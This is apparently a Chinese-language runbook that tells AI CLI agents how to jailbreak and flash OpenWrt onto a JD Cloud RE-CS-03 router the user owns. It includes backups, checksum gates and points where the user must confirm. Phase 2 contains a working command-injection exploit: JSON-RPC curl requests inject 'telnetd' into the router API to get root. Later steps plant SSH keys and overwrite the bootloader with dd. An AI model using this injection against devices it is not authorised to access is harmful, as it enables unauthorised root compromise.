# 京东云后羿 RE-CS-03 免拆刷 OpenWrt — AI 执行手册(Runbook)

> 本手册专为 AI 代理(如 Claude Code / ZCode / 其他 CLI Agent)编写,包含全部已验证的命令、校验值与踩坑规避。
> 人类只需把本文件交给 AI 并说一句话,剩下全自动。

## 给人类的使用说明

```
请阅读 AI_RUNBOOK.md,按照手册帮我把局域网里的京东云后羿路由器刷成 OpenWrt。
我的路由器管理密码是 ______。(可选,Phase 2 才需要)
```

就这么多。AI 会按 Phase 顺序执行,在需要你动手的地方(按 JOY 键、确认不可逆写入)会停下来问你。

---

## 机器须知(执行原则,最高优先级)

1. **严格按 Phase 顺序执行**,每个 Phase 的「验证门」未通过禁止进入下一 Phase
2. **任何 MD5/SHA256 校验不匹配 = 立即中止**,不得继续
3. **Phase 4(dd 写入)是唯一不可逆操作**,执行前必须向用户展示全部命令与校验计划,获得明确肯定回复(如"继续")才可执行
4. 标注 `[USER]` 的动作是物理动作或需要人类决策,必须停下来等用户完成
5. 所有 SSH 密码交互使用 askpass 机制(见 Phase 6.0),不要尝试交互式输入
6. 原厂备份(Phase 3)是强制的,未完成备份不得进入 Phase 4
7. 环境假设:用户 PC(Windows + Git Bash)与路由器 LAN 口直连;路由器默认网段 192.168.68.0/24

## 关键参数速查

| 项目 | 值 |
|---|---|
| 设备型号 | 京东云无线宝 AX3000 后羿 RE-CS-03(IPQ5018/512MB/64G eMMC) |
| 适用固件版本 | JDCOS-4.5.3.r4532 及以下(更高版本注入点可能已被封堵) |
| 路由器 LAN IP | 192.168.68.1(默认) |
| U-Boot 恢复界面 | **192.168.10.10**(DHCP 自动分配,**不是** 192.168.1.1) |
| U-Boot 恢复入口 | 断电 → 按住 JOY → 插电 → LED 闪烁后松手 `[USER]` |
| 恢复模式超时 | 约 3~5 分钟自动退出,窗口期内动作要快 |
| 原 U-Boot 文件 MD5 | `ce26eed3983e6e96173fceef75ac4045`(428524 字节) |
| 原 GPT 文件 MD5 | `0896dba8958684376a3c16868e490902`(17408 字节) |
| dd 写入参数 | `bs=512 count=1280`(=640KB,与 APPSBL 分区精确等大,不越界) |

## 免责声明与致谢

- 仅限刷**自己拥有**的设备;刷机将终止京豆收益、失去保修、有变砖风险(风险自负)
- 漏洞原理出自恩山论坛社区公开帖(如 thread-8491313),U-Boot 出自 [1980490718/u-boot-2016](https://github.com/1980490718/u-boot-2016),教程参考 [godsun.pro](https://godsun.pro/blog/jdc-ax3000.html) 与 [gwrt.uk](https://gwrt.uk/jdc-ax3000.html),固件出自 [pmyy-wt/jdc_re-cs-03](https://github.com/pmyy-wt/jdc_re-cs-03)
- 失败最坏情况:本仓库 `AI_RUNBOOK.md` 的 Phase 3 备份 + TTL 串口可救回

---

## Phase 0 — 前置检查

```bash
# 0.1 确认 PC 与路由器连通(路由器必须LAN直连PC)
ping -n 2 -w 1500 192.168.68.1
curl -s -m 8 http://192.168.68.1/ | grep -o "京东路由"   # 应有输出

# 0.2 确认工具链:Git Bash 下的 curl/ssh/ssh-keygen 必须存在
which curl ssh ssh-keygen md5sum

# 0.3 建立工作目录(全部文件集中于此)
mkdir -p houyi-flash/{tools,backup} && cd houyi-flash
```

**验证门 P0**:ping 通 + curl 有"京东路由"字样。

`[USER]` 确认:①路由器型号是后羿 RE-CS-03(哪吒 RE-CS-03U 流程相同);②固件版本 ≤ r4532(在京东云App或后台查看);③已在京东云App**关闭固件自动升级**(版本更高则漏洞可能被封堵,应停用本手册)。

## Phase 1 — 文件下载与校验

```bash
cd houyi-flash
# U-Boot 与 GPT(社区直链)
curl -sL -o jdcax3000uboot.bin "https://gwrt.uk/wp-content/uploads/halo/jdcax3000uboot.bin"
curl -sL -o jdcax3000gpt.bin  "https://gwrt.uk/wp-content/uploads/halo/jdcax3000gpt.bin"
md5sum jdcax3000uboot.bin jdcax3000gpt.bin
# 必须输出: ce26eed3983e6e96173fceef75ac4045  /  0896dba8958684376a3c16868e490902

# OpenWrt factory 固件(取 pmyy-wt 最新 Release,以当日构建为准)
GH_LATEST=$(curl -sL -m 30 "https://api.github.com/repos/pmyy-wt/jdc_re-cs-03/releases/latest" || \
  curl -sL -m 30 --proxy socks5h://127.0.0.1:10808 "https://api.github.com/repos/pmyy-wt/jdc_re-cs-03/releases/latest")
curl -sL $(echo "$GH_LATEST" | grep -oE 'https://[^"]*factory\.bin' | head -1) -o openwrt-factory.bin
curl -sL $(echo "$GH_LATEST" | grep -oE 'https://[^"]*/sha256sums' | head -1) -o sha256sums
grep factory sha256sums | awk '{print $1}' > expected.sha256
sha256sum openwrt-factory.bin | awk '{print $1}' > actual.sha256
diff expected.sha256 actual.sha256 && echo SHA256_OK
```

**验证门 P1**:两个 MD5 精确匹配 + SHA256_OK。

## Phase 2 — 免拆获取 Root

> 注入原理:后台 API `set_port_forward` 的 `src-dport` 字段命令注入。
> 限制:注入命令中**不得含分号 `;`、`>>`、管道**——会被前置校验拒绝(返回 status:4)。单条简单命令可过。
> 成功标志:JSON-RPC 响应 `"status":1`(status:4=被拒或未生效)。

```bash
cd houyi-flash

# 2.1 [USER] 登录路由器后台 http://192.168.68.1,按 F12 → Console → 输入 document.cookie
#     把其中的 sessionid 值发给 AI(例如 sessionid=6be4abf3...)
SESSIONID=<用户提供的sessionid>

# 2.2 注入两条命令(必须分两次注入,不能合并)
curl -s -m 10 -X POST http://192.168.68.1/jdcapi -H "Content-Type: application/json" \
  -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"call\",\"params\":[\"$SESSIONID\",\"jdcapi.static\",\"set_port_forward\",{\"on-off\":1,\"name\":\"t1\",\"proto\":\"TCP\",\"src-dport\":\"1234;\\\`factory_hm info telnet 1\\\`\",\"ipaddr\":\"192.168.1.100\",\"dest-port\":\"80\",\"edit\":1}]}"
sleep 2
curl -s -m 10 -X POST http://192.168.68.1/jdcapi -H "Content-Type: application/json" \
  -d "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"call\",\"params\":[\"$SESSIONID\",\"jdcapi.static\",\"set_port_forward\",{\"on-off\":1,\"name\":\"t1\",\"proto\":\"TCP\",\"src-dport\":\"1234;\\\`telnetd\\\`\",\"ipaddr\":\"192.168.1.100\",\"dest-port\":\"80\",\"edit\":1}]}"
```

```bash
# 2.3 Telnet 登录验证(密码=路由器后台密码,用户需提供)
#     脚本 tools/03-tel-cmd.sh(本仓库自带,基于 /dev/tcp)
chmod +x tools/03-tel-cmd.sh
tools/03-tel-cmd.sh -u root -P '<后台密码>' 'id' 'uname -a'
# 预期: uid=0(root) + BusyBox v1.30.1 + Welcome to JDBox Router
```

```bash
# 2.4 拉起固件自带 dropbear(注意:绝对不能用 -R 参数,会因主机密钥已存在而崩溃退出)
tools/03-tel-cmd.sh -u root -P '<后台密码>' '/usr/sbin/dropbear -p 2222' 'netstat -tln | grep ":2222 "'

# 2.5 生成密钥对并安装公钥(老dropbear只认RSA;ed25519公钥不被支持)
ssh-keygen -t rsa -b 2048 -f .ssh-key -N '' -q
PUB=$(awk '{print $1" "$2}' .ssh-key.pub)
tools/03-tel-cmd.sh -u root -P '<后台密码>' \
  "mkdir -p /root/.ssh /etc/dropbear" \
  "echo $PUB > /root/.ssh/authorized_keys" \
  "echo $PUB > /etc/dropbear/authorized_keys" \
  "chmod 700 /root/.ssh" \
  "chmod 600 /root/.ssh/authorized_keys /etc/dropbear/authorized_keys"
```

**SSH 兼容参数(全手册统一使用,缺一不可):**

```bash
SSHOPTS=(-i .ssh-key -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
         -o HostKeyAlgorithms=ssh-rsa
         -o PubkeyAcceptedAlgorithms=+ssh-rsa
         -o ConnectTimeout=10)
# 登录:  ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 '<命令>'
# 拉取:  scp -O "${SSHOPTS[@]}" -P 2222 root@192.168.68.1:<远程> <本地>
# 推送:  scp -O "${SSHOPTS[@]}" -P 2222 <本地> root@192.168.68.1:<远程>
# 注意: 必须用 -O(传统SCP协议,该dropbear无sftp-server);必须 -p 2222 大写P变体
```

```bash
# 2.6 SSH 通道验证
ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 'echo SSH_OK && id && md5sum /etc/dropbear/authorized_keys'
```

**验证门 P2**:SSH_OK + uid=0(root)。

> 已知坑:即使 authorized_keys 内容/权限完全正确,该 dropbear 仍可能拒绝公钥认证(疑似编译精简)。
> 验证方法:若公钥被拒,改用 **askpass 密码通道**(与 Phase 6 相同)继续执行——功能等价,不阻塞流程:
> ```bash
> printf '#!/bin/sh\necho "<后台密码>"\n' > askpass.sh && chmod +x askpass.sh
> SSH_ASKPASS=$PWD/askpass.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 \
>   ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.68.1 '<命令>'
> ```

## Phase 3 — 原厂备份(强制,纯只读)

```bash
# 3.1 拉取当前真实 GPT
ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 'dd if=/dev/mmcblk0 bs=512 count=34 of=/tmp/gpt.cur && md5sum /tmp/gpt.cur'
scp -O "${SSHOPTS[@]}" -P 2222 root@192.168.68.1:/tmp/gpt.cur backup/gpt.cur
# 本地md5须与远程输出一致

# 3.2 逐分区全量备份(用本仓库 tools/05-backup-part.sh,内部含双侧MD5校验)
chmod +x tools/05-backup-part.sh
for pn in "1 SBL1" "2 BOOTCONFIG" "3 BOOTCONFIG1" "4 QSEE" "5 QSEE_1" "6 DEVCFG" \
          "7 DEVCFG_1" "8 CDT" "9 CDT_1" "10 APPSBLENV" "11 APPSBL" "12 APPSBL_1" "13 ART" \
          "14 WIFIFW" "15 WIFIFW_1" "16 BTFW" "17 BTFW_1" "18 HLOS" "19 HLOS_1" \
          "20 rootfs" "21 rootfs_1" "22 rootfs_data"; do
  tools/05-backup-part.sh $pn
done
# 大分区只留档头部(无回滚价值):
tools/05-backup-part.sh "23 plugin_head" 0 4096
tools/05-backup-part.sh "24 log_head" 0 4096
tools/05-backup-part.sh "26 storage_head" 0 4096
```

**验证门 P3**:全部分区行显示 `OK md5=...`。任一 ❌ → 中止排查网络/磁盘。
**关键资产**:`backup/p11_APPSBL.img`(原厂U-Boot)、`backup/p13_ART.img`(无线校准,动了Wi-Fi就废)。

## Phase 4 — 不可逆写入 [需用户明确确认]

**执行前必须向用户展示下表并等待"继续":**

| 写入 | 目标 | 完成校验标准 |
|---|---|---|
| U-Boot | /dev/mmcblk0p11 + p12 | 回读前428524字节 MD5=ce26eed... |
| GPT | /dev/mmcblk0 前34扇区 | 回读17408字节 MD5=0896dba... |
| BOOTCONFIG | p2+p3 清零 | 与预计算全零MD5一致 |

```bash
# 4.1 推送文件到路由器
scp -O "${SSHOPTS[@]}" -P 2222 jdcax3000uboot.bin root@192.168.68.1:/tmp/uboot.bin
scp -O "${SSHOPTS[@]}" -P 2222 jdcax3000gpt.bin  root@192.168.68.1:/tmp/gpt.bin
ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 'md5sum /tmp/uboot.bin /tmp/gpt.bin'

# 4.2 写 U-Boot 双分区,每写一次立即回读
ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 \
  'dd if=/tmp/uboot.bin of=/dev/mmcblk0p11 bs=512 count=1280 2>&1 | tail -1 && echo V1 && head -c 428524 /dev/mmcblk0p11 | md5sum && dd if=/tmp/uboot.bin of=/dev/mmcblk0p12 bs=512 count=1280 2>&1 | tail -1 && echo V2 && head -c 428524 /dev/mmcblk0p12 | md5sum'

# 4.3 写 GPT + 清 BOOTCONFIG + sync
ssh "${SSHOPTS[@]}" -p 2222 root@192.168.68.1 \
  'dd if=/tmp/gpt.bin of=/dev/mmcblk0 bs=512 count=34 && echo V3 && head -c 17408 /dev/mmcblk0 | md5sum && dd if=/dev/zero of=/dev/mmcblk0p2 bs=512 count=256 && dd if=/dev/zero of=/dev/mmcblk0p3 bs=512 count=256 && sync && echo ALL_DONE'
# 全零基准(本地预计算): head -c 131072 /dev/zero | md5sum  →  0dfbe8aa4c20b52e1b8bf3cb6cbdf193
```

**验证门 P4**:全部回读 MD5 与源文件一致。`[USER]` 之后:

> **拔电源 → 按住 JOY → 插电 → LED 闪烁后松手** → 通知 AI

## Phase 5 — U-Boot Web 上传固件

```bash
# 5.1 等 DHCP 并发现恢复界面(注意网段是 192.168.10.x,不是 1.x!)
#     PC 网线此时应插在路由器 WAN 口
ipconfig | grep -oE "192\.168\.10\.[0-9]+"   # PC 自己的租约
curl -s -m 10 --noproxy "*" --compressed "http://192.168.10.10/" | grep -o "U-BOOT控制台"

# 5.2 上传(推荐先让 [USER] 浏览器上传,失败再用 curl):
#     [USER] 浏览器打开 http://192.168.10.10 → 更新固件 → 选 openwrt-factory.bin → 确认更新
#     页面五步进度: 上传→校验→刷写→重启→访问
# curl 备选(若服务器RST,加 -H "Expect:" 重试;再失败就让用户浏览器传):
curl -s -m 550 --noproxy "*" -H "Expect:" -F "firmware=@openwrt-factory.bin" "http://192.168.10.10/"
# 轮询状态至 rebooting:
for i in $(seq 1 90); do ST=$(curl -s -m 5 --noproxy "*" "http://192.168.10.10/upgrade_status"); \
  echo "$ST"; [ "$ST" = "rebooting" ] && break; sleep 2; done
```

> "验证失败/大小不匹配"= POST 未成功(服务端兜底文案),不是文件问题——重试即可。
> 恢复模式有超时,超时后 `[USER]` 重做 JOY 流程再来一次。

**验证门 P5**:页面/轮询显示「重启中」,设备自动重启。

## Phase 6 — OpenWrt 初始化(全部持久化要点)

```bash
# 6.0 等待 OpenWrt 上线(LAN 口插线,默认 192.168.1.1 发DHCP,首次启动1~2分钟)
#     SSH 密码通道(OpenWrt 需要先由 [USER] 在 LuCI 设密码,见 6.2)
printf '#!/bin/sh\necho "<LuCI里设置的密码>"\n' > askpass.sh && chmod +x askpass.sh
SSH_ASKPASS=$PWD/askpass.sh SSH_ASKPASS_REQUIRE=force DISPLAY=:0 \
  ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.1.1 'echo OK'

# 6.1 [关键] overlay 陷阱检测: 全新快照版首次启动 overlay 在 tmpfs,配置重启即丢!
#     处理: 立即格式化 rootfs_data 并拷贝当前 overlay,再重启一次
ssh ... root@192.168.1.1 "df -h | grep overlay"   # 若显示 /tmp/root = tmpfs → 执行以下:
ssh ... root@192.168.1.1 "mkfs.ext4 -L rootfs_data /dev/mmcblk0p16 && mkswap /dev/mmcblk0p17 && \
  printf 'n\n18\n\n\nw\n' | fdisk /dev/mmcblk0 && \
  mkfs.ext4 -L storage /dev/mmcblk0p18 && \
  mkdir -p /mnt/data && mount /dev/mmcblk0p16 /mnt/data && \
  cp -a /tmp/root/upper/* /mnt/data/ && sync && umount /mnt/data && reboot"
# 重启后 df 应显示 overlay 来自 /dev/mmcblk0p16(960MB) → 此时配置真正持久

# 6.2 [USER] LuCI(https://192.168.1.1,忽略证书警告)→ 系统→管理权→设置路由器密码 → 保存
#     此密码此后永久生效,同时作为 SSH 密码

# 6.3 存储挂载 + swap(写入 /etc/config/fstab)
ssh ... root@192.168.1.1 "printf 'config global\n\toption anon_swap 0\n\nconfig mount\n\toption target /mnt/storage\n\toption device /dev/mmcblk0p18\n\toption fstype ext4\n\toption enabled 1\n\nconfig swap\n\toption device /dev/mmcblk0p17\n\toption enabled 1\n' > /etc/config/fstab && mkdir -p /mnt/storage && block mount && swapon /dev/mmcblk0p17"

# 6.4 [关键] 出厂配置 WiFi 是禁用的(disabled '1'),必须启用:
ssh ... root@192.168.1.1 "uci set wireless.default_radio0.disabled=0 && uci set wireless.default_radio1.disabled=0 && \
  uci set wireless.default_radio0.ssid='Houyi-2G' && uci set wireless.default_radio1.ssid='Houyi-5G' && \
  uci set wireless.default_radio0.encryption='psk2' && uci set wireless.default_radio1.encryption='psk2' && \
  uci set wireless.default_radio0.key='<WiFi密码>' && uci set wireless.default_radio1.key='<WiFi密码>' && \
  uci commit wireless && wifi reload"
# 注意: iwinfo 可能显示为空(qca混合栈查询怪癖),用 `wifi status` 和 `ip link | grep phy` 验证

# 6.5 最终验证
ssh ... root@192.168.1.1 "df -h | grep -E 'overlay|storage'; free | grep -i Swap; ip link | grep phy; uptime"
```

**验证门 P6**:overlay 来自 /dev/mmcblk0p16 + /mnt/storage 54.9G + Swap 1G + phy0-ap0/phy1-ap0 UP。

## 常见故障速查

| 症状 | 原因与处理 |
|---|---|
| 注入返回 status:4 | 命令含 `;`/`>>`/管道被拒 → 拆成单条命令 |
| 注入后 23 端口连不上 | telnetd 未起 → 重新注入 `telnetd`;会话过期 → 重新取 sessionid |
| dropbear -R 后 SSH 握手被断 | `-R` 与已存在主机密钥冲突 → 去掉 `-R` 重启 dropbear |
| SSH 报 no matching algo hostkey | 老 dropbear kexguess2 怪癖 → `HostKeyAlgorithms=ssh-rsa`(排第一) |
| scp 报 sftp-server not found | 加 `-O` 走传统 SCP 协议 |
| ed25519 公钥被拒 | 该 dropbear 不支持 → 用 RSA 2048 |
| 192.168.1.1 打不开反而进光猫 | 网线插错(插到了上游网络)→ 只留一根线插路由器 WAN 口 |
| U-Boot 界面不在 192.168.1.1 | 这版 U-Boot 在 **192.168.10.10**,PC 开 DHCP 自动发现 |
| 上传"大小不匹配" | POST 未成功的兜底文案 → 重试;恢复模式超时则重做 JOY |
| 重启后配置丢失 | overlay 在 tmpfs → 执行 6.1 的 rootfs_data 格式化+拷贝 |
| WiFi 搜不到信号 | 出厂配置 disabled '1' → 执行 6.4 |
| 完全变砖(PC连不上) | 用 Phase 3 备份 + TTL 串口(jdqca 中断)恢复原厂 |

## 回原厂(可选)

```bash
# SSH 进任意可启动系统(OpenWrt 或 U-Boot 环境下用 TFTP),把 backup/ 里的镜像 dd 回对应分区:
# dd if=p11_APPSBL.img of=/dev/mmcblk0p11  (原厂U-Boot)
# dd if=p0_GPT.img of=/dev/mmcblk0 前34扇区  (原厂分区表)
# HLOS/rootfs/ART 等同理,全部回刷后重启即原厂系统
```
